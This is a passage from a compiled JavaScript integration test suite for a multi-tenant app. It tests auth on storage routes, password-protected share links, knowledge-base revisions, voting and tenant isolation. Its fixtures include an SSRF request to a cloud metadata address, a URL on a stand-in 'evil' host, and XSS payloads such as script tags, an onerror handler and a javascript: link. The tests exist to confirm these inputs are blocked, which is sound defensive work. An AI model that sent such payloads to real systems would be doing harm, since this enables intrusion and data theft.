            (0, vitest_1.expect)(vote2).toMatchObject({ helpfulCount: 1, unhelpfulCount: 1, totalVotes: 2, helpfulRatio: 0.5 });
            // Duplicate vote by emp-1 does not double count
            const voteDup = await cloud_drive_vault_service_1.KbRevisionService.recordArticleVote("tenant-kb", "art-1", {
                voterKey: "emp-1",
                helpful: true,
            });
            (0, vitest_1.expect)(voteDup).toMatchObject({ helpfulCount: 1, unhelpfulCount: 1, totalVotes: 2, helpfulRatio: 0.5 });
            // emp-2 switches vote to helpful
            const voteSwitch = await cloud_drive_vault_service_1.KbRevisionService.recordArticleVote("tenant-kb", "art-1", {
                voterKey: "emp-2",
                helpful: true,
            });
            (0, vitest_1.expect)(voteSwitch).toMatchObject({ helpfulCount: 2, unhelpfulCount: 0, totalVotes: 2, helpfulRatio: 1 });
        });
    });
    // ─── 4. Express HTTP Integration Tests ─────────────────────────────────────
    (0, vitest_1.describe)("Express HTTP Integration — tenant-storage.routes.ts & knowledge-base.routes.ts", () => {
        function buildStorageApp(userResolver) {
            const app = (0, express_1.default)();
            app.use(express_1.default.json());
            app.use((req, _res, next) => {
                const u = userResolver();
                if (u)
                    req.user = u;
                next();
            });
            app.use("/api/v1/tenant/storage", tenant_storage_routes_1.tenantStorageRouter);
            return app;
        }
        function buildKbApp(userResolver) {
            const app = (0, express_1.default)();
            app.use(express_1.default.json());
            app.use((req, _res, next) => {
                const u = userResolver();
                if (u)
                    req.user = u;
                next();
            });
            app.use("/api/knowledge-base", knowledge_base_routes_1.knowledgeBaseRouter);
            return app;
        }
        (0, vitest_1.it)("enforces JWT & admin auth on /cloud-drives and /shares while allowing unauthenticated /public/shares/:token* with 401/200/410", async () => {
            cloud_drive_vault_service_1.CloudDriveVaultService.setDnsLookup(deterministicDnsLookup);
            let currentUser = null;
            const app = buildStorageApp(() => currentUser);
            // 1. Unauthenticated requests to protected cloud-drives & shares routes -> 401
            (0, vitest_1.expect)((await invokeApp(app, "GET", "/api/v1/tenant/storage/cloud-drives")).status).toBe(401);
            (0, vitest_1.expect)((await invokeApp(app, "PUT", "/api/v1/tenant/storage/cloud-drives/google_drive", { clientId: "x" })).status).toBe(401);
            (0, vitest_1.expect)((await invokeApp(app, "GET", "/api/v1/tenant/storage/shares")).status).toBe(401);
            (0, vitest_1.expect)((await invokeApp(app, "POST", "/api/v1/tenant/storage/shares", { fileName: "a.pdf" })).status).toBe(401);
            // Existing storage route remains protected
            (0, vitest_1.expect)((await invokeApp(app, "GET", "/api/v1/tenant/storage/summary")).status).toBe(401);
            // 2. Non-admin employee receives 403
            currentUser = { userId: "emp-1", tenantId: "tenant-http-1", roles: ["employee"] };
            (0, vitest_1.expect)((await invokeApp(app, "GET", "/api/v1/tenant/storage/cloud-drives")).status).toBe(403);
            (0, vitest_1.expect)((await invokeApp(app, "POST", "/api/v1/tenant/storage/shares", { fileName: "a.pdf" })).status).toBe(403);
            // 3. Tenant admin configures cloud drive, initiates PKCE, indexes file, and gets SSRF blocked (400)
            currentUser = { userId: "admin-1", tenantId: "tenant-http-1", roles: ["tenant_admin"] };
            const ssrfSave = await invokeApp(app, "PUT", "/api/v1/tenant/storage/cloud-drives/onedrive", {
                clientId: "od-client",
                customEndpointUrl: "http://169.254.169.254/latest/meta-data/",
                enabled: true,
            });
            (0, vitest_1.expect)(ssrfSave.status).toBe(400);
            (0, vitest_1.expect)(ssrfSave.json.success).toBe(false);
            const okSave = await invokeApp(app, "PUT", "/api/v1/tenant/storage/cloud-drives/google_drive", {
                clientId: "gd-client-id",
                clientSecret: "gd-client-secret-topsecret-4444",
                accessToken: "gd-access-token-secret-5555",
                accountEmail: "storage@http-tenant.example",
                enabled: true,
            });
            (0, vitest_1.expect)(okSave.status).toBe(200);
            (0, vitest_1.expect)(okSave.json.provider.connected).toBe(true);
            (0, vitest_1.expect)(okSave.json.provider.maskedClientSecret).toContain("4444");
            (0, vitest_1.expect)(okSave.text).not.toContain("topsecret");
            const pkceRes = await invokeApp(app, "POST", "/api/v1/tenant/storage/cloud-drives/google_drive/oauth-start", { redirectUri: "https://erp.http-tenant.example/oauth/google-drive/callback" });
            (0, vitest_1.expect)(pkceRes.status).toBe(200);
            (0, vitest_1.expect)(pkceRes.json.codeChallengeMethod).toBe("S256");
            (0, vitest_1.expect)(pkceRes.json.authorizeUrl).toContain("accounts.google.com");
            const ssrfFile = await invokeApp(app, "POST", "/api/v1/tenant/storage/cloud-drives/google_drive/files", {
                externalFileId: "bad-1",
                name: "imds.txt",
                webUrl: "https://rebind-imds.evil.test/steal",
            });
            (0, vitest_1.expect)(ssrfFile.status).toBe(400);
            (0, vitest_1.expect)(ssrfFile.json.code).toBe("PRIVATE_IP_BLOCKED");
            const okFile = await invokeApp(app, "POST", "/api/v1/tenant/storage/cloud-drives/google_drive/files", {
                externalFileId: "file-900",
                name: "Offer-Letter-Template.docx",
                mimeType: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
                sizeBytes: 34200,
                webUrl: "https://drive.google.com/file/d/file-900/view",
            });
            (0, vitest_1.expect)(okFile.status).toBe(201);
            const listFiles = await invokeApp(app, "GET", "/api/v1/tenant/storage/cloud-drives/files?search=Offer");
            (0, vitest_1.expect)(listFiles.status).toBe(200);
            (0, vitest_1.expect)(listFiles.json.files).toHaveLength(1);
            (0, vitest_1.expect)(listFiles.json.files[0].externalFileId).toBe("file-900");
            // 4. Tenant admin creates password-protected maxDownloads=1 share
            const createShare = await invokeApp(app, "POST", "/api/v1/tenant/storage/shares", {
                fileName: "Signed-NDA.pdf",
                mimeType: "application/pdf",
                sizeBytes: 98304,
                password: "NdaPassword#2026",
                maxDownloads: 1,
                expiresInHours: 24,
            });
            (0, vitest_1.expect)(createShare.status).toBe(201);
            const rawToken = createShare.json.token;
            (0, vitest_1.expect)(rawToken).toBeTruthy();
            // 5. Drop auth completely (unauthenticated external recipient!)
            currentUser = null;
            const inspectRes = await invokeApp(app, "GET", `/api/v1/tenant/storage/public/shares/${encodeURIComponent(rawToken)}`);
            (0, vitest_1.expect)(inspectRes.status).toBe(200);
            (0, vitest_1.expect)(inspectRes.json.share).toMatchObject({
                fileName: "Signed-NDA.pdf",
                requiresPassword: true,
                remainingDownloads: 1,
            });
            // Wrong password -> 401
            const badPassRes = await invokeApp(app, "POST", `/api/v1/tenant/storage/public/shares/${encodeURIComponent(rawToken)}/access`, { password: "wrong-password" });
            (0, vitest_1.expect)(badPassRes.status).toBe(401);
            (0, vitest_1.expect)(badPassRes.json.code).toBe("INVALID_SHARE_PASSWORD");
            // Correct password -> 200
            const goodPassRes = await invokeApp(app, "POST", `/api/v1/tenant/storage/public/shares/${encodeURIComponent(rawToken)}/access`, { password: "NdaPassword#2026" });
            (0, vitest_1.expect)(goodPassRes.status).toBe(200);
            (0, vitest_1.expect)(goodPassRes.json.authorized).toBe(true);
            (0, vitest_1.expect)(goodPassRes.json.remainingDownloads).toBe(0);
            // Exhausted maxDownloads -> 410
            const exhaustedRes = await invokeApp(app, "POST", `/api/v1/tenant/storage/public/shares/${encodeURIComponent(rawToken)}/access`, { password: "NdaPassword#2026" });
            (0, vitest_1.expect)(exhaustedRes.status).toBe(410);
            (0, vitest_1.expect)(exhaustedRes.json.code).toBe("SHARE_DOWNLOAD_LIMIT_REACHED");
            // 6. Admin creates another share and revokes it -> unauthenticated inspect returns 410
            currentUser = { userId: "admin-1", tenantId: "tenant-http-1", roles: ["tenant_admin"] };
            const revCreated = await invokeApp(app, "POST", "/api/v1/tenant/storage/shares", {
                fileName: "Temp-Doc.pdf",
                expiresInHours: 12,
            });
            const revRes = await invokeApp(app, "POST", `/api/v1/tenant/storage/shares/${revCreated.json.share.id}/revoke`);
            (0, vitest_1.expect)(revRes.status).toBe(200);
            (0, vitest_1.expect)(revRes.json.share.status).toBe("revoked");
            currentUser = null;
            const revokedInspect = await invokeApp(app, "GET", `/api/v1/tenant/storage/public/shares/${encodeURIComponent(revCreated.json.token)}`);
            (0, vitest_1.expect)(revokedInspect.status).toBe(410);
            (0, vitest_1.expect)(revokedInspect.json.code).toBe("SHARE_REVOKED");
        });
        (0, vitest_1.it)("strips XSS on KB create/update, records revisions with one-click rollback, and tracks voting", async () => {
            let currentUser = {
                userId: "user-kb-1",
                tenantId: "tenant-kb-http",
                name: "Alice Writer",
            };
            const app = buildKbApp(() => currentUser);
            // Existing /categories route works
            const catsRes = await invokeApp(app, "GET", "/api/knowledge-base/categories");
            (0, vitest_1.expect)(catsRes.status).toBe(200);
            (0, vitest_1.expect)(catsRes.json.categories.length).toBeGreaterThanOrEqual(4);
            const categoryId = catsRes.json.categories[0].id;
            // POST /articles strips XSS & creates v1 revision
            const createRes = await invokeApp(app, "POST", "/api/knowledge-base/articles", {
                categoryId,
                title: "Security Onboarding",
                summary: "Mandatory checklist<script>alert(0)</script>",
                content: '<h2>Checklist</h2><p>Enable 2FA</p><script>alert("xss")</script><img src="x" onerror="steal()" />',
                status: "PUBLISHED",
            });
            (0, vitest_1.expect)(createRes.status).toBe(201);
            const articleId = createRes.json.article.id;
            const v1RevisionId = createRes.json.revision.id;
            (0, vitest_1.expect)(createRes.json.article.content).toContain("<h2>Checklist</h2><p>Enable 2FA</p>");
            (0, vitest_1.expect)(createRes.json.article.content.toLowerCase()).not.toContain("<script");
            (0, vitest_1.expect)(createRes.json.article.content.toLowerCase()).not.toContain("onerror");
            (0, vitest_1.expect)(createRes.json.article.summary.toLowerCase()).not.toContain("<script");
            (0, vitest_1.expect)(createRes.json.revision.versionLabel).toBe("v1");
            // PUT /articles/:id strips XSS & creates v2 revision
            const updateRes = await invokeApp(app, "PUT", `/api/knowledge-base/articles/${articleId}`, {
                title: "Security Onboarding v2",
                content: '<h2>Checklist v2</h2><ul><li>Enable Hardware Key</li></ul><a href="javascript:alert(1)">Bad</a>',
                changeNote: "Added hardware key step",
            });
            (0, vitest_1.expect)(updateRes.status).toBe(200);
            (0, vitest_1.expect)(updateRes.json.article.title).toBe("Security Onboarding v2");
            (0, vitest_1.expect)(updateRes.json.article.content).toContain("<li>Enable Hardware Key</li>");
            (0, vitest_1.expect)(updateRes.json.article.content.toLowerCase()).not.toContain("javascript:");
            (0, vitest_1.expect)(updateRes.json.revision.versionLabel).toBe("v2");
            // GET /articles/:id/revisions lists [v2, v1]
            const revListRes = await invokeApp(app, "GET", `/api/knowledge-base/articles/${articleId}/revisions`);
            (0, vitest_1.expect)(revListRes.status).toBe(200);
            (0, vitest_1.expect)(revListRes.json.revisions.map((r) => r.versionLabel)).toEqual(["v2", "v1"]);
            // POST /articles/:id/revisions/:revisionId/rollback restores v1 & records v3
            const rollbackRes = await invokeApp(app, "POST", `/api/knowledge-base/articles/${articleId}/revisions/${v1RevisionId}/rollback`);
            (0, vitest_1.expect)(rollbackRes.status).toBe(200);
            (0, vitest_1.expect)(rollbackRes.json.revision.versionLabel).toBe("v3");
            (0, vitest_1.expect)(rollbackRes.json.article.title).toBe("Security Onboarding");
            (0, vitest_1.expect)(rollbackRes.json.article.content).toContain("Enable 2FA");
            // Subsequent GET /articles/:idOrSlug reflects rolled-back content
            const getArtRes = await invokeApp(app, "GET", `/api/knowledge-base/articles/${articleId}`);
            (0, vitest_1.expect)(getArtRes.status).toBe(200);
            (0, vitest_1.expect)(getArtRes.json.article.title).toBe("Security Onboarding");
            (0, vitest_1.expect)(getArtRes.json.article.content).toContain("Enable 2FA");
            // Voting by user 1 (helpful) and user 2 (unhelpful)
            const vote1 = await invokeApp(app, "POST", `/api/knowledge-base/articles/${articleId}/vote`, {
                helpful: true,
            });
            (0, vitest_1.expect)(vote1.status).toBe(200);
            (0, vitest_1.expect)(vote1.json.helpfulCount).toBe(1);
            (0, vitest_1.expect)(vote1.json.unhelpfulCount).toBe(0);
            (0, vitest_1.expect)(vote1.json.helpfulRatio).toBe(1);
            currentUser = { userId: "user-kb-2", tenantId: "tenant-kb-http", name: "Bob Reader" };
            const vote2 = await invokeApp(app, "POST", `/api/knowledge-base/articles/${articleId}/vote`, {
                helpful: false,
            });
            (0, vitest_1.expect)(vote2.status).toBe(200);
            (0, vitest_1.expect)(vote2.json.helpfulCount).toBe(1);
            (0, vitest_1.expect)(vote2.json.unhelpfulCount).toBe(1);
            (0, vitest_1.expect)(vote2.json.helpfulRatio).toBe(0.5);
            (0, vitest_1.expect)(vote2.json.article.helpfulCount).toBe(1);
            (0, vitest_1.expect)(vote2.json.article.notHelpfulCount).toBe(1);
            // Cross-tenant isolation: another tenant receives 404 for article revisions
            currentUser = { userId: "evil-1", tenantId: "tenant-other-kb", name: "Other Tenant" };
            const crossTenantRev = await invokeApp(app, "GET", `/api/knowledge-base/articles/${articleId}/revisions`);
            (0, vitest_1.expect)(crossTenantRev.status).toBe(404);
        });
    });
});
